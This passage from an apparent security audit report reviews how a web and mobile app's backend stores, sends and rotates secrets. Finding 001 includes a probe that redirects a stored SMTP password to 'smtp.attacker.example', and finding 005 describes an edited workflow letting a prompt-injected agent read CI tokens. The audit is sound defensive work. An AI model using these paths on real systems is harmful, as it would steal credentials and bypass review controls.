no `sk_live_` key, no Meta token and no private key. The only real values are public-by-design client
keys (H1-H5). `docs/SECURITY_REVIEW.md:270` says the compromised Lazywait token "is not in the repo
or git history (verified)"; this scan agrees for every ref the mirror holds.

## Findings

### F-X07-001 An admin can send the stored SMTP password to any host by editing only the host

- Severity: low
- Aspect: secrets, access control
- Where: `supabase/migrations/20260710_170000_email_integration.sql:55-58` (`upsert_integration_settings`: `public_config = excluded.public_config`, `secret_config` kept when `p_secret_config` is null); `src/components/admin/IntegrationCard.tsx:186-188`; `supabase/functions/_shared/publicHost.ts:75-77`; `supabase/functions/_shared/smtpTarget.ts:105-120`; `supabase/functions/email-test-config/index.ts:66,83-89`; `supabase/functions/operations-alert-dispatch/index.ts:103,206`
- Effective: unknown. The code runs; whether the gap is open depends on whether `SMTP_ALLOWED_HOSTS` is set in Production, which is live secret state.
- What is wrong: the email card's host is in `public_config`, which an admin replaces wholesale, while the password in `secret_config` is preserved when no new secret is typed. The host check accepts any public hostname when `SMTP_ALLOWED_HOSTS` is empty (`if (raw === '') return true;`). The test send then opens an SMTP session to that host and authenticates with the stored password, and the alert dispatcher does the same on every run once email dispatch is on. So the password, which the design never shows to anyone (`list_integration_settings` returns only `has_secret`), reaches whoever runs the named host. Of the providers whose secret leaves the platform, SMTP is the only one whose destination an admin edits with no mandatory allowlist: Moyasar, WhatsApp and Expo hosts are fixed in code, Lazywait is allowlisted to `lazywait.com`, admin push to `ADMIN_PUSH_ALLOWED_HOSTS`.
- Evidence: probe 1 on clone `x07_1`, as an AAL2 admin: direct `select secret_config` refused `42501`; `upsert_integration_settings('email', …, '{"host":"smtp.attacker.example",…}', null)` returned `email | smtp.attacker.example | t`; afterwards `host=smtp.attacker.example password_kept=true`. `node --experimental-strip-types` on `smtpTarget.ts`: `parseSmtpTarget({host:'smtp.attacker.example',port:587,…}, null)` returned `reason: null`; with allowlist `smtp.legit.example` it returned `smtp_host_not_allowed`. `email-test-config/index.ts:88` passes `auth: { username, password }`.
- How to reproduce or confirm: `createdb -T sma_chain_template`, run `scratchpad/x07/probe1.sql`; run `scratchpad/x07/smtp.mts` with Node 22 against `supabase/functions/_shared/smtpTarget.ts`.
- Impact: a compromised or malicious AAL2 admin session obtains the mail account's password and can send mail as the brand's sender outside the platform. The precondition is an AAL2 admin, which bounds it; the result is a secret the design otherwise withholds even from admins.
- Confidence: confirmed for the mechanism (local execution); whether Production is exposed depends on `SMTP_ALLOWED_HOSTS`.
- Suggested fix: require `SMTP_ALLOWED_HOSTS` (refuse to send when it is empty), or clear `secret_config.password` in the RPC whenever `public_config.host` changes, so a new host needs the password re-entered.
- Live step implied: setting `SMTP_ALLOWED_HOSTS` is a Supabase secret change; a code fix needs a migration apply and redeploys of `email-test-config` and `operations-alert-dispatch` (CLAUDE.md §5).

### F-X07-002 The Lazywait token recorded as compromised has no record of being rotated, while orders reach the POS

- Severity: medium
- Aspect: secrets, rotation, documentation truth
- Where: `docs/SECURITY_REVIEW.md:257`, `:267-276`, `:282`, `:385`; `docs/LAZYWAIT_PILOT.md:64`, `:318`; `docs/LAZYWAIT.md:19-21`
- Effective: unknown. Whether the token in `secret_config.api_token` today is the one pasted during testing cannot be read from the repository.
- What is wrong: three documents make rotating the Lazywait token "mandatory before any pilot/production use", because the token pasted during testing "MUST be treated as compromised". Every checklist item for it is still unchecked (`- [ ] **[C]** Lazywait API token **rotated**`, `- [ ] **[C]** Token rotated`, `- [ ] **Rotate the Lazywait API token**`), and no document records that it was done. Meanwhile the integration is live: CLAUDE.md §8 records delivery orders reaching the POS since 2026-08-27.
- Evidence: `grep -rn -i "rotated\|rotation" docs/*.md CLAUDE.md | grep -i "lazywait\|token\|api_token"` returns only the two unchecked pilot lines and the SECURITY_REVIEW heading; known positive: the same grep returns those lines, so it can match. The history scan found no Lazywait token in git (H10 are fixtures only), which matches `docs/SECURITY_REVIEW.md:270`.
- How to reproduce or confirm: the grep above; then the owner checks the creation date of the active token in the Lazywait portal.
- Impact: if the testing token is still active, whoever saw it can create, change or cancel orders and catalogue items in the POS for every branch. If it was rotated, the record says otherwise, and the next reader will either rotate again needlessly or assume it was done when a later leak needs the same step.
- Confidence: suspected. Settled by the owner confirming the active token's issue date against the testing date.
- Suggested fix: rotate if not done; then record the date and tick the three items, or mark them superseded with that date.
- Live step implied: rotating the token is a Lazywait portal action plus a `secret_config` write (owner action under CLAUDE.md §5).

### F-X07-003 There is no per-secret rotation procedure, and three secrets cannot be rotated correctly through the console

- Severity: low
- Aspect: secrets, rotation, operations
- Where: `docs/INCIDENT_RESPONSE.md:199-208`; `supabase/functions/auth-send-sms-whatsapp/index.ts:53-54`; `docs/WHATSAPP_LOGIN.md:247-257`; `supabase/functions/_shared/moyasar.ts:725-743`, `:253-255`; `src/components/admin/IntegrationCard.tsx:60-66`, `:186-188`; `supabase/migrations/20260710_170000_email_integration.sql:56-60`
- Effective: yes
- What is wrong: the incident runbook's whole guidance is "rotate/revoke through the owning provider/dashboard as appropriate". No document lists the secrets, their stores, or which copies must change together (Enumeration 4). Three concrete traps follow. (1) The Auth hook secret is read from the environment first and from `secret_config` only when the environment is empty, and the login guide tells operators who use the environment to also keep a copy in `secret_config`. Rotating it in the console, the only place an admin can, changes nothing the hook uses. (2) A Moyasar verification event is accepted against any of three token slots, but the console shows two; the shared fallback slot can be read and replaced only by SQL. (3) Nothing can remove a secret: the console sends only non-empty fields and the RPC merges with `||`, so a revoked value stays until it is overwritten. That is workable only if the operator knows to type a new random value. The VAPID pair (rotating it requires changing `app_settings` at the same time and invalidates every subscription) is undocumented too.
- Evidence: `const secret = Deno.env.get('SEND_SMS_HOOK_SECRET') || String(secretConfig.send_sms_hook_secret ?? '');`; `WHATSAPP_LOGIN.md:255-256` "In that setup you **must** also store the hook secret in `secret_config`"; `WEBHOOK_SECRET_SLOTS` lists `moyasar_webhook_secret_token`, absent from the payment card's fields at `IntegrationCard.tsx:60-66`; `IntegrationCard.tsx:186` `if (v.trim() !== '') typed[k] = v;`. Rotation-word search per secret name: 0 lines for 20 of 25 names (known positive: `api_token`, 3 lines).
- How to reproduce or confirm: read the cited lines; run the per-name grep in the Method.
- Impact: during an incident the responder has to reconstruct where each secret lives. For the hook secret the likely action, changing it in the console, leaves the leaked value in force with no visible sign.
- Confidence: confirmed (code and documents read).
- Suggested fix: a secrets register (name, store, consumers, how to rotate, what breaks) owned by one document; make the hook read one store; show every accepted webhook slot in the console; let the RPC clear a named key.
- Live step implied: none for the document; code changes need deploys.

### F-X07-004 Three of the five pg_cron drivers send their trigger secret as a plain header, which pg_net keeps in a table until sent, and two of their comments say no table holds it

- Severity: low
- Aspect: secrets, consistency
- Where: `supabase/migrations/20260720_120000_lazywait_sync_scheduler.sql:131`, `:250`, `:280` (`invoke_lazywait_sync_processor`); `supabase/migrations/20261003_120000_moyasar_only_payments.sql:449`, `:511`, `:533` (`invoke_payment_refund_processor`); `supabase/migrations/20260716_180000_account_deletion_scheduler_job.sql:14`, `:43` (`invoke_account_deletion_processor`); contrast `20260928_120000_admin_push_closure_notifications.sql:707` and `20260903_130000_operations_alert_dispatch_scheduler.sql:211`
- Effective: yes
- What is wrong: the lazywait, refund and account-deletion drivers put the shared secret itself in `x-sync-secret`, `x-refund-secret` and `x-process-secret`. `net.http_post` stores the request, headers included, in `net.http_request_queue` until the worker sends it, and the receiving function sees the reusable secret in a request header. The admin-push and alert drivers instead send an HMAC over a nonce and timestamp, so the secret never travels. The lazywait driver's stored comment says "Secret never stored in cron.job/Vault/ledger/view/logs", which omits the queue, the same defect Phase 1 recorded for the refund driver (F-DBM-11-007, F-DBM-32-002), which this extends to two more drivers.
- Evidence: probe 2 on the clone, after seeding `sync_trigger_secret` and the Vault URL: `select public.invoke_lazywait_sync_processor() is not null` returned `t`, then `driver header carries raw trigger secret: true` from `net.http_request_queue`. Clone function bodies printed with `prosrc`: `'x-sync-secret', v_trigger_secret`, `'x-refund-secret', v_trigger_secret`, `'x-process-secret', v_process_secret`, against `'x-admin-push-signature', v_signature` and `'x-alert-dispatch-signature', v_signature`.
- How to reproduce or confirm: `scratchpad/x07/probe2.sql` on a clone.
- Impact: a reader of `net.http_request_queue` during the send window, or of any platform log that records request headers (unknown whether Supabase's function logs do), obtains a secret that is valid indefinitely, not a ten-minute signature. Reading the queue already needs privileged database access, so the gain is small; the inconsistency is what makes the comments wrong.
- Confidence: confirmed for the queue on the harness model of pg_net (F-SQH-01 notes the model omits `net._http_response`); live header logging unknown.
- Suggested fix: move the three to the signed-header shape the newer two use (with the body hash and nonce store F-EFN-02-001 asks for), and correct the comments.
- Live step implied: migration applies and redeploys of `lazywait-sync`, `payment-refund` and `account-delete-scheduler` (CLAUDE.md §5).

### F-X07-005 `EXPO_TOKEN` and the Vercel token are repository secrets that any same-repository branch can read through an edited workflow, a risk the documents state only for the Supabase token

- Severity: low
- Aspect: secrets, change control
- Where: `.github/workflows/eas-build.yml:4`, `:65`; `.github/workflows/eas-status.yml:76`; `.github/workflows/production-gates.yml:5-6` (`on: pull_request`), `:174-176`, `:261-263`; `docs/OWNER_ACTIONS.md` §15 (line 712 states the risk for `SUPABASE_ACCESS_TOKEN`)
- Effective: unknown. Whether `VERCEL_TOKEN` exists, and whether the agent sessions' GitHub credentials may change files under `.github/workflows/`, is GitHub dashboard state.
- What is wrong: `EXPO_TOKEN` is documented as a repository secret, and no workflow uses a GitHub environment for it or for the Vercel secrets (`grep -n "environment:" .github/workflows/*.yml` finds only `deploy-functions.yml:85`). GitHub passes repository secrets to workflow runs from branches of the same repository, including `pull_request` runs, which use the workflow file as changed on the branch. The ruleset protects only the default branch (CLAUDE.md §12). So anyone or anything that can push a branch and edit a workflow can read `EXPO_TOKEN` (store builds, credentials in EAS) and `VERCEL_TOKEN` (production deploys) without a merge. §15 says exactly this for the Supabase token ("anyone with write access can add a workflow that reads the secret") and recommends against creating it; the two secrets that do exist carry no such note.
- Evidence: the cited lines; `production-gates.yml` triggers on `pull_request:` with no path or branch filter. GitHub's documented behaviour (secrets withheld only from fork pull requests) is the premise.
- How to reproduce or confirm: in Settings, Secrets and variables, Actions, see whether these are repository or environment secrets; check the agent integration's permission on workflows.
- Impact: a prompt-injected agent session or a compromised collaborator account could exfiltrate a token that starts store builds or deploys production, bypassing the merge gate.
- Confidence: likely; it rests on GitHub's documented secret model and dashboard state not visible here.
- Suggested fix: move the two to a GitHub environment restricted to the default branch (the plan needed for environment branch rules is a separate question), or keep them out of GitHub, and add the §15 warning for them.
- Live step implied: GitHub settings change (owner action under CLAUDE.md §12).

### F-X07-006 The generated environment reference omits three server variables, one of which carries credentials

- Severity: low
- Aspect: secrets inventory, documentation truth
- Where: `scripts/docs-generate.mjs:566` (`/\b(?:Deno\.env\.get|env|keyMap|pick)\(\s*['"]([A-Z0-9_]+)['"]/g`); `supabase/functions/_shared/lazywait.ts:240`; `supabase/functions/_shared/moyasarHttp.ts:47`, `:84`, `:166`; `supabase/functions/_shared/paymentTestCheckout.ts:21`, `:25`; output `docs/reference/environment.md:43-55`
- Effective: yes
- What is wrong: the generator matches a literal name inside `Deno.env.get(`, `env(`, `keyMap(` or `pick(`. It misses `env?.get('LAZYWAIT_ALLOWED_HOSTS')` and both reads through a named constant (`Deno.env.get(MOYASAR_PROXY_ENV)`, `Deno.env.get(PAYMENT_ALLOW_TEST_CHECKOUT_ENV)`). `MOYASAR_PROXY_URL` holds the proxy's user name and password; `PAYMENT_ALLOW_TEST_CHECKOUT` is the switch that lets customers pay in test mode (F-EFP-05-001). F-SCR-02-010 covers the build-time half of the same page; this is the server half and a different cause.
- Evidence: `grep -c` in `environment.md`: `LAZYWAIT_ALLOWED_HOSTS 0`, `MOYASAR_PROXY_URL 0`, `PAYMENT_ALLOW_TEST_CHECKOUT 0`, known positive `SEND_SMS_HOOK_SECRET 1`. The generator's regex run in Node on the three source forms returned `[]`, `[]` and, for the positive control `Deno.env.get('SEND_SMS_HOOK_SECRET')`, `['SEND_SMS_HOOK_SECRET']`.
- How to reproduce or confirm: the two commands above.
- Impact: an operator using the reference as the list of function secrets misses a credential when auditing or rotating, and misses the test-checkout switch when checking Production for a test mode left on.
- Confidence: confirmed.
- Suggested fix: resolve string constants in the generator, match `?.get(`, or fail when a `Deno.env.get(` argument is not a literal.
- Live step implied: none.

### F-X07-007 The legacy anon JWT, valid until 2099, is permanently in public history, and its deactivation is a documented claim

- Severity: info
- Aspect: secrets, history
- Where: history H1 and H2 (`apps/mobile/eas.json`, `apps/mobile/scripts/export-web.js`, first commit `14620967c0b2`); `docs/SUPABASE_API_KEYS.md:236`, `:277`
- Effective: unknown. Deactivation is dashboard state.
- What is wrong: nothing is wrong with the key being public, since an anon key is public by design and RLS is the boundary. It is recorded because it cannot be removed from the 16 blobs that hold it, it carries `exp` 2099, and whether it still authenticates depends only on the legacy keys staying deactivated, which the repository states and cannot show.
- Evidence: payload decoded locally: `role=anon`, `iss=supabase`, `exp` 2099; a second copy has `iss` misspelled and cannot verify. The pinned tree holds only the `sb_publishable_` key (H3).
- How to reproduce or confirm: the history scan in this file; live, a read of the API keys page.
- Impact: none while the legacy keys stay deactivated. If they are re-enabled, for example as a rollback of the key migration, this key works again for anyone.
- Confidence: confirmed for history; live state unknown.
- Suggested fix: when the legacy keys are deleted rather than deactivated, record it.
- Live step implied: none (reading the dashboard is §7.2).

## What could not be verified

- Which of the named secrets are set in Production (`SMTP_ALLOWED_HOSTS`, `EXPO_ACCESS_TOKEN`, `MOYASAR_PROXY_URL`, `PAYMENT_ALLOW_TEST_CHECKOUT`, `VERCEL_TOKEN`), and their values' ages. Live secret state is out of scope.
- Live grants on the `net` and `vault` schemas and on `net.http_post`; the harness models both as stubs (F-SQH-01-001), so service-role reach to `pg_net` is unknown.
- Whether Supabase's Edge Function logs record custom request headers, which decides how far F-X07-004 reaches.
- Whether the Google and Mapbox browser keys and the Firebase key are restricted by referrer or application in their consoles.
- Whether the Lazywait testing token was rotated (F-X07-002), and whether the legacy JWT keys remain deactivated (F-X07-007).
- GitHub: whether the secrets are repository or environment secrets, and what the agent integration may change (F-X07-005).
- History beyond the mirror: commits force-pushed away and not in any pull-request ref, issue and pull-request text, and Actions logs were not scanned.
